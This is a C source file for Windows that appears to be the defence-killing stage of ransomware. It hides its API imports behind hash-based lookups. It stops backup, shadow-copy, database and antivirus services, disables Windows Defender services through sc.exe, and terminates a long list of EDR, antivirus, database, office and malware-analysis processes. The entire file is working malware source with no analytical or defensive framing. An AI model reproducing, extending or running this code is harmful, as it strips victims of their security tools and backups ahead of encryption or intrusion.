#include <windows.h>
#include <tlhelp32.h>
#include <winsvc.h>
#include <stdlib.h>

static unsigned _h32(const char* s){ unsigned x=2166136261u; while(*s){ x^=(unsigned char)*s++; x*=16777619u; } return x; }
static void* _fn(unsigned hh, const WCHAR* m){ static unsigned kh[64]; static void* kv[64]; static int kn; int i; for(i=0;i<kn;i++) if(kh[i]==hh) return kv[i]; HMODULE hm=GetModuleHandleW(m); if(!hm) hm=LoadLibraryW(m); void* r=0; if(hm){ BYTE* b=(BYTE*)hm; IMAGE_DOS_HEADER* ds=(IMAGE_DOS_HEADER*)b; IMAGE_NT_HEADERS* nt=(IMAGE_NT_HEADERS*)(b+ds->e_lfanew); IMAGE_DATA_DIRECTORY* dd=&nt->OptionalHeader.DataDirectory[0]; if(dd->VirtualAddress){ IMAGE_EXPORT_DIRECTORY* e=(IMAGE_EXPORT_DIRECTORY*)(b+dd->VirtualAddress); DWORD* nm=(DWORD*)(b+e->AddressOfNames); WORD* od=(WORD*)(b+e->AddressOfNameOrdinals); for(i=0;i<(int)e->NumberOfNames;i++){ if(_h32((char*)(b+nm[i]))==hh){ r=(void*)GetProcAddress(hm,(LPCSTR)(ULONG_PTR)(e->Base+od[i])); break; } } } } if(kn<64){ kh[kn]=hh; kv[kn]=r; kn++; } return r; }

#define pOpenSCManagerA ((SC_HANDLE (WINAPI*)(LPCSTR,LPCSTR,DWORD))_fn(0xC181AC4D, L"advapi32.dll"))
#define pOpenServiceA ((SC_HANDLE (WINAPI*)(SC_HANDLE,LPCSTR,DWORD))_fn(0x71FF101B, L"advapi32.dll"))
#define pCloseServiceHandle ((BOOL (WINAPI*)(SC_HANDLE))_fn(0x2E47FE60, L"advapi32.dll"))
#define pControlService ((BOOL (WINAPI*)(SC_HANDLE,DWORD,LPSERVICE_STATUS))_fn(0xC13850B5, L"advapi32.dll"))
#define pEnumDependentServicesA ((BOOL (WINAPI*)(SC_HANDLE,DWORD,LPENUM_SERVICE_STATUSA,DWORD,LPDWORD,LPDWORD))_fn(0x86E2923A, L"advapi32.dll"))
#define pQueryServiceStatusEx ((BOOL (WINAPI*)(SC_HANDLE,SC_STATUS_TYPE,LPBYTE,DWORD,LPDWORD))_fn(0x498CB79D, L"advapi32.dll"))

static const CHAR* services_to_stop[] = { "vss", "sql", "svc$", "memtas", "mepocs", "sophos", "veeam", "backup", "GxVss", "GxBlr", "GxFWD", "GxCVD", "GxCIMgr", "DefWatch", "ccEvtMgr", "ccSetMgr", "SavRoam", "RTVscan", "QBFCService", "QBIDPService", "Intuit.QuickBooks.FCS", "QBCFMonitorService", "YooBackup", "YooIT", "zhudongfangyu", "sophos", "stc_raw_agent", "VSNAPVSS", "VeeamTransportSvc", "VeeamDeploymentService", "VeeamNFSSvc", "veeam", "PDVFSService", "BackupExecVSSProvider", "BackupExecAgentAccelerator", "BackupExecAgentBrowser", "BackupExecDiveciMediaService", "BackupExecJobEngine", "BackupExecManagementService", "BackupExecRPCService", "AcrSch2Svc", "AcronisAgent", "CASAD2DWebSvc", "CAARCUpdateSvc", "WinDefend", "WdNisSvc", "Sense", "wscsvc", "SecurityHealthService" };
static const CHAR* services_to_disable[] = { "WinDefend", "WdNisSvc", "Sense", "wscsvc", "SecurityHealthService" };

static const WCHAR* processes_to_stop[] = { L"sql.exe", L"oracle.exe", L"ocssd.exe", L"dbsnmp.exe", L"synctime.exe", L"agntsvc.exe", L"isqlplussvc.exe", L"xfssvccon.exe", L"mydesktopservice.exe", L"ocautoupds.exe", L"encsvc.exe", L"firefox.exe", L"tbirdconfig.exe", L"mydesktopqos.exe", L"ocomm.exe", L"dbeng50.exe", L"sqbcoreservice.exe", L"excel.exe", L"infopath.exe", L"msaccess.exe", L"mspub.exe", L"onenote.exe", L"outlook.exe", L"powerpnt.exe", L"steam.exe", L"thebat.exe", L"thunderbird.exe", L"visio.exe", L"winword.exe", L"wordpad.exe", L"notepad.exe", L"MsMpEng.exe", L"MpCmdRun.exe", L"NisSrv.exe", L"MpDefenderCoreService.exe", L"SecurityHealthService.exe", L"SecurityHealthSystray.exe", L"MsSense.exe", L"CSFalconService.exe", L"CSFalconUser.exe", L"SentinelAgent.exe", L"SentinelServiceHost.exe", L"SentinelStaticEngine.exe", L"SentinelHelperService.exe", L"SentinelUI.exe", L"CortexXDR.exe", L"Cytool.exe", L"cyserver.exe", L"CyOptics.exe", L"Traps.exe", L"elastic-endpoint.exe", L"elastic-agent.exe", L"winlogbeat.exe", L"filebeat.exe", L"SophosHealth.exe", L"SophosFS.exe", L"SophosFileScanner.exe", L"SAVAdminService.exe", L"SAVService.exe", L"SophosClean.exe", L"SophosMcsAgent.exe", L"SophosUI.exe", L"SSPService.exe", L"hmpalert.exe", L"TmListen.exe", L"NTRtScan.exe", L"TmCCSF.exe", L"TMBMSRV.exe", L"TmPfw.exe", L"SfCtlCom.exe", L"TMAS_OL.exe", L"tmwscsvc.exe", L"McAfeeServiceHost.exe", L"mfevtps.exe", L"mcshield.exe", L"mfeann.exe", L"McAPExe.exe", L"mfemms.exe", L"McAfeeFirewall.exe", L"masvc.exe", L"macmnsvc.exe", L"masvcmgr.exe", L"ccSvcHst.exe", L"Rtvscan.exe", L"Smc.exe", L"SmcGui.exe", L"SepMasterService.exe", L"avp.exe", L"avpui.exe", L"kavfs.exe", L"kavfsslp.exe", L"klnagent.exe", L"vsserv.exe", L"bdagent.exe", L"bdservicehost.exe", L"epsecurityservice.exe", L"epupdateservice.exe", L"xpolicymanager.exe", L"bdredline.exe", L"productagent.exe", L"bdvpnservice.exe", L"ekrn.exe", L"egui.exe", L"eraagent.exe", L"eoppmonitor.exe", L"AvastSvc.exe", L"AvastUI.exe", L"aswidsagent.exe", L"afwserv.exe", L"avgsvc.exe", L"avgui.exe", L"avgnt.exe", L"avguard.exe", L"sched.exe", L"MBAMService.exe", L"mbamtray.exe", L"mbam.exe", L"WRSA.exe", L"WRSVC.exe", L"SBAMSvc.exe", L"SBAMTray.exe", L"VipreUI.exe", L"AVKService.exe", L"avkcl.exe", L"GDscan.exe", L"GDFirewallTray.exe", L"fshoster.exe", L"fsdevcon.exe", L"fsulservice.exe", L"fsav.exe", L"cavwp.exe", L"cmdagent.exe", L"cis.exe", L"PSUAService.exe", L"cpda.exe", L"cpmon.exe", L"cptray.exe", L"FortiClient.exe", L"FortiESNAC.exe", L"FCSSched.exe", L"FortiTray.exe", L"fmon.exe", L"fcappdb.exe", L"ZSATunnel.exe", L"ZSAUpdater.exe", L"stAgent.exe", L"nsClientService.exe", L"CylanceSvc.exe", L"CylanceUI.exe", L"BBAgent.exe", L"xagt.exe", L"xagtnotif.exe", L"cb.exe", L"CarbonBlack.exe", L"RepMgr.exe", L"RepUtils.exe", L"CybereasonActiveProbe.exe", L"CynetAgent.exe", L"CynetMS.exe", L"HuntressAgent.exe", L"HuntressUpdater.exe", L"QualysAgent.exe", L"qgs.exe", L"ir_agent.exe", L"TaniumClient.exe", L"TaniumCX.exe", L"Sysmon.exe", L"Sysmon64.exe", L"Velociraptor.exe", L"osqueryd.exe", L"wazuh-agent.exe", L"ossec-agent.exe", L"splunkd.exe", L"splunk-win-host.exe", L"zabbix_agentd.exe", L"nscp.exe", L"NSClient++.exe", L"CcmExec.exe", L"IntuneManagementExtension.exe", L"sqlservr.exe", L"sqlbrowser.exe", L"sqlagent.exe", L"MsDtsSrvr.exe", L"ReportingServicesService.exe", L"mysqld.exe", L"mysqld-nt.exe", L"mariadbd.exe", L"postgres.exe", L"mongod.exe", L"redis-server.exe", L"memcached.exe", L"firebird.exe", L"tnslsnr.exe", L"store.exe", L"EdgeTransport.exe", L"wbengine.exe", L"VeeamAgent.exe", L"Veeam.EndPoint.Service.exe", L"VeeamTransport.exe", L"veeamjobman.exe", L"bpcd.exe", L"bpbkar32.exe", L"benetns.exe", L"bengine.exe", L"cascheduler.exe", L"TrueImageMonitor.exe", L"afcdpsrv.exe", L"ReflectBin.exe", L"ReflectService.exe", L"cvd.exe", L"ClMgrS.exe", L"vmms.exe", L"vmwp.exe", L"vmcompute.exe", L"VBoxSVC.exe", L"VirtualBoxVM.exe", L"prl_disp_service.exe", L"devenv.exe", L"Code.exe", L"idea64.exe", L"pycharm64.exe", L"studio64.exe", L"mstsc.exe", L"chrome.exe", L"msedge.exe", L"iexplore.exe", L"explorer.exe", L"procmon.exe", L"procmon64.exe", L"procexp.exe", L"procexp64.exe", L"autoruns.exe", L"autoruns64.exe", L"tcpview.exe", L"systeminformer.exe", L"processhacker.exe", L"wireshark.exe", L"dumpcap.exe", L"fiddler.exe", L"x64dbg.exe", L"ida64.exe", L"ida.exe", L"windbg.exe", L"cdb.exe", L"ollydbg.exe", L"dnspy.exe", L"pestudio.exe" };

static BOOL _svc_disable(const CHAR* n) { for (int i = 0; i < _countof(services_to_disable); i++) if (!lstrcmpiA(services_to_disable[i], n)) return TRUE; return FALSE; }

static void _trace(const char* n) { HANDLE h = CreateFileA("C:\\kobs.txt", FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE, 0, OPEN_ALWAYS, 0, 0); if (h == INVALID_HANDLE_VALUE) return; DWORD w; WriteFile(h, n, (DWORD)lstrlenA(n), &w, 0); WriteFile(h, "\r\n", 2, &w, 0); CloseHandle(h); }
static void _tracew(const WCHAR* n) { CHAR b[128]; if (WideCharToMultiByte(CP_ACP, 0, n, -1, b, 128, 0, 0) > 0) _trace(b); }

static void _disable_sc(const CHAR* n) { CHAR cl[160]; lstrcpyA(cl, "sc.exe config "); lstrcatA(cl, n); lstrcatA(cl, " start= disabled"); STARTUPINFOA si; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si); PROCESS_INFORMATION pi; if (CreateProcessA(0, cl, 0,0,0, CREATE_NO_WINDOW, 0,0, &si, &pi)) { WaitForSingleObject(pi.hProcess, 8000); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } }

void _stop_services() {
    SERVICE_STATUS_PROCESS sspMain; SERVICE_STATUS_PROCESS sspDep;
    DWORD dwBytesNeeded; DWORD dwCount;
    DWORD dwStartTime = GetTickCount(); DWORD dwTimeout = 25000;
    HANDLE heap = GetProcessHeap();
    if (SC_HANDLE scManager = pOpenSCManagerA(0, 0, SC_MANAGER_ALL_ACCESS)) {
        for (int i = 0; i < _countof(services_to_stop); i++) {
            if (GetTickCount() - dwStartTime > dwTimeout) break;
            _trace(services_to_stop[i]);
            SC_HANDLE schHandle = pOpenServiceA(scManager, services_to_stop[i], SERVICE_STOP | SERVICE_QUERY_STATUS | SERVICE_ENUMERATE_DEPENDENTS);
            if (schHandle) {
                if (_svc_disable(services_to_stop[i])) _disable_sc(services_to_stop[i]);
                if (pQueryServiceStatusEx(schHandle, SC_STATUS_PROCESS_INFO, (LPBYTE)&sspMain, sizeof(sspMain), &dwBytesNeeded)) {
                    if (sspMain.dwCurrentState != SERVICE_STOPPED && sspMain.dwCurrentState != SERVICE_STOP_PENDING) {
                        LPENUM_SERVICE_STATUSA lpDependencies = 0;
                        if (!pEnumDependentServicesA(schHandle, SERVICE_ACTIVE, 0, 0, &dwBytesNeeded, &dwCount) && GetLastError() == ERROR_MORE_DATA) {
                            if (lpDependencies = (LPENUM_SERVICE_STATUSA)HeapAlloc(heap, 0, dwBytesNeeded)) {
                                if (pEnumDependentServicesA(schHandle, SERVICE_ACTIVE, lpDependencies, dwBytesNeeded, &dwBytesNeeded, &dwCount)) {
                                    for (DWORD d = 0; d < dwCount; d++) {
                                        ENUM_SERVICE_STATUSA* ed = lpDependencies + d;
                                        if (SC_HANDLE hDep = pOpenServiceA(scManager, ed->lpServiceName, SERVICE_STOP | SERVICE_QUERY_STATUS)) {
                                            if (pControlService(hDep, SERVICE_CONTROL_STOP, (LPSERVICE_STATUS)&sspDep)) {
                                                DWORD t0 = GetTickCount();
                                                for (;;) { DWORD w = sspDep.dwWaitHint; Sleep(w > 750 ? 750 : (w ? w : 100)); if (!pQueryServiceStatusEx(hDep, SC_STATUS_PROCESS_INFO, (LPBYTE)&sspDep, sizeof(sspDep), &dwBytesNeeded)) break; if (sspDep.dwCurrentState == SERVICE_STOPPED) break; if (GetTickCount() - t0 > 8000) break; }
                                            }
                                            pCloseServiceHandle(hDep);
                                        }
                                    }
                                }
                                HeapFree(heap, 0, lpDependencies);
                            }
                        }
                        if (pControlService(schHandle, SERVICE_CONTROL_STOP, (LPSERVICE_STATUS)&sspMain)) {
                            DWORD t0 = GetTickCount();
                            for (;;) { DWORD w = sspMain.dwWaitHint; Sleep(w > 750 ? 750 : (w ? w : 100)); if (!pQueryServiceStatusEx(schHandle, SC_STATUS_PROCESS_INFO, (LPBYTE)&sspMain, sizeof(sspMain), &dwBytesNeeded)) break; if (sspMain.dwCurrentState == SERVICE_STOPPED) break; if (GetTickCount() - t0 > 8000) break; }
                        }
                    }
                }
                pCloseServiceHandle(schHandle);
            }
        }
        _trace("END");
        pCloseServiceHandle(scManager);
    }
}

void _stop_processes() {
    _trace("P-START");
    HANDLE hSnapShot = CreateToolhelp32Snapshot(TH32CS_SNAPALL, 0);
    PROCESSENTRY32W pEntry; pEntry.dwSize = sizeof(pEntry);
    BOOL hRes = Process32FirstW(hSnapShot, &pEntry);
    while (hRes) {
        for (int i = 0; i < _countof(processes_to_stop); i++) {
            if (lstrcmpiW(processes_to_stop[i], pEntry.szExeFile) == 0) {
                _tracew(pEntry.szExeFile);
                HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, 0, (DWORD)pEntry.th32ProcessID);
                if (hProcess != NULL) { TerminateProcess(hProcess, 9); CloseHandle(hProcess); }
                break;
            }
        }
        hRes = Process32NextW(hSnapShot, &pEntry);
    }
    CloseHandle(hSnapShot);
    _trace("P-END");
}

int main() { _stop_services(); _stop_processes(); return 0; }
